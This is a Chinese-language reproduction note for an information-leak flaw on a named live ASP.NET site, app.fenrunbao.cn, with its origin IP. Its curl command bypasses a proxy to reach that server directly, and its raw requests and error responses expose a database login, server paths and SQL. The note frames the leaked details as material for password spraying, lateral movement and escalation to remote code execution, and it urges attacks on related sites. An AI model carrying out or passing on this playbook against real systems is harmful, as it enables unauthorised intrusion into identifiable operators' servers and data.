# fenrunbao APP版 app.fenrunbao.cn customErrors=Off：未处理异常页泄露数据库账号/物理路径/业务 SQL

## 适用面
- ASP.NET WebForms 站点 `customErrors mode="Off"`（或未配置且未自定义错误页），任何匿名可触达、会抛未处理异常的入口（首页/登录/注册/ashx 处理器等）都会把详细 YSOD 直出给匿名访问者；
- 典型信号：500 响应头带 `X-AspNet-Version`，页尾注释「此错误页可能包含敏感信息，因为 ASP.NET 通过 <customErrors mode="Off"/> 被配置为显示详细错误消息」。

## 已验证入口与环境
- 目标：`https://app.fenrunbao.cn/`（fenrunbao APP版，真实源站 47.99.166.9）
- 环境：IIS/8.5，Microsoft .NET Framework 4.0.30319（响应头 X-AspNet-Version: 4.0.30319）
- 部署物理路径：`d:\web\<产品名>APP版\m\`（login.aspx.cs / register.aspx.cs / sapi\Handler.ashx 同目录）
- 数据访问：System.Data.OleDb（OleDbException），SQL Server 类后端

## 前置条件与直连要点（重要）
1. 无需任何凭据；
2. 该站经平台代理访问会 TLS 握手失败，必须直连源站：
   `curl -sk --noproxy '*' --resolve app.fenrunbao.cn:443:47.99.166.9 https://app.fenrunbao.cn/`
3. Host 头必须为目标域名：`Host: 47.99.166.9`（或用 IP 直访不带 Host）→ HTTP.sys 400 Invalid Hostname，属正常分流行为，不是漏洞消失；
4. 目标域名当前解析 47.99.166.9，打同族站点时先自行解析更新源站 IP。

## 复现步骤

### 1) 根路径触发 DB 连接异常（主判据）
```
GET / HTTP/1.1
Host: app.fenrunbao.cn
Connection: close
```
```
HTTP/1.1 500 Internal Server Error
Server: Microsoft-IIS/8.5
X-AspNet-Version: 4.0.30319

<title>用户 '<DB登录名>' 登录失败。</title>
异常详细信息: System.Data.OleDb.OleDbException: 用户 '<DB登录名>' 登录失败。
源错误(行79): this.lj1.DataSource=AcDt.GetDataTable("select top 1 * from as_Refer where type='dlads' order by orderno asc")
源文件: d:\web\<产品名>APP版\m\login.aspx.cs 行: 79
<!-- 此错误页可能包含敏感信息，因为 ASP.NET 通过 <customErrors mode="Off"/> 被配置为显示详细错误消息 -->
```
（OleDbException 0x80040E4D = 登录失败）

### 2) 注册页泄露另一处源码路径与业务 SQL
```
GET /register.aspx HTTP/1.1
Host: app.fenrunbao.cn
```
→ HTTP/1.1 500，register.InitializeData() at `d:\web\<产品名>APP版\m\register.aspx.cs:66`，SQL: `select isduanxin from as_SetTiXian`

### 3) AJAX 处理器泄露实现细节
```
GET /sapi/Handler.ashx HTTP/1.1
Host: app.fenrunbao.cn
```
→ HTTP/1.1 500，NullReferenceException at `d:\web\<产品名>APP版\m\sapi\Handler.ashx:24`（`context.Request["Dox"].Split(',')`，可知存在 Dox 参数以逗号分隔取值）

## 判据（什么算命中）
- 500 页面为详细 YSOD（异常详细信息/源错误/源文件/堆栈/版本 四段及以上齐全），而非友好错误页；
- 拿到 DB 登录名（OleDbException 用户 'xxx' 登录失败）或物理路径或业务 SQL 任一 → info-leak 成立。

## 单次响应可直接收获的情报清单
- DB 登录名（可做口令喷洒候选/内网横向情报）；
- 数据库类型与驱动（OleDb + SQL Server 语法）、真实业务表名（as_Refer / as_SetTiXian）与字段（orderno / isduanxin）；
- 站点物理盘符与目录结构（d:\web\…\m\，m 为移动端子目录，暗示存在同级 PC 站）；
- 源码文件名与行号（login.aspx.cs / register.aspx.cs / sapi\Handler.ashx）→ 后续路径穿越/源码读取的精确定位目标；
- .NET/ASP.NET 精确版本 → ViewState 反序列化面评估（配合 machineKey 获取可升级 RCE）。

## 失败时的常见原因
- DB 认证恢复后根路径不再 500 → 换其它必抛异常的入口：`/sapi/Handler.ashx`（缺 Dox 参数即 NullReference）、不存在的 .aspx、类型转换参数；
- 走了平台代理 → TLS 握手失败误判为站挂；务必 `--noproxy '*'` + `--resolve` 直连；
- Host 头错误 → 400 Invalid Hostname，是 HTTP.sys 分流，不是打点失败；
- 目标换了 CDN/源站 → 先重新解析域名再 --resolve。

## 附带结论
- 同一失败状态（DB 用户登录失败恒 500）说明取证时整站数据库认证已失效、业务不可用——同族其余站点若同样 500，优先怀疑共享 DB 凭据整体失效而非单站故障。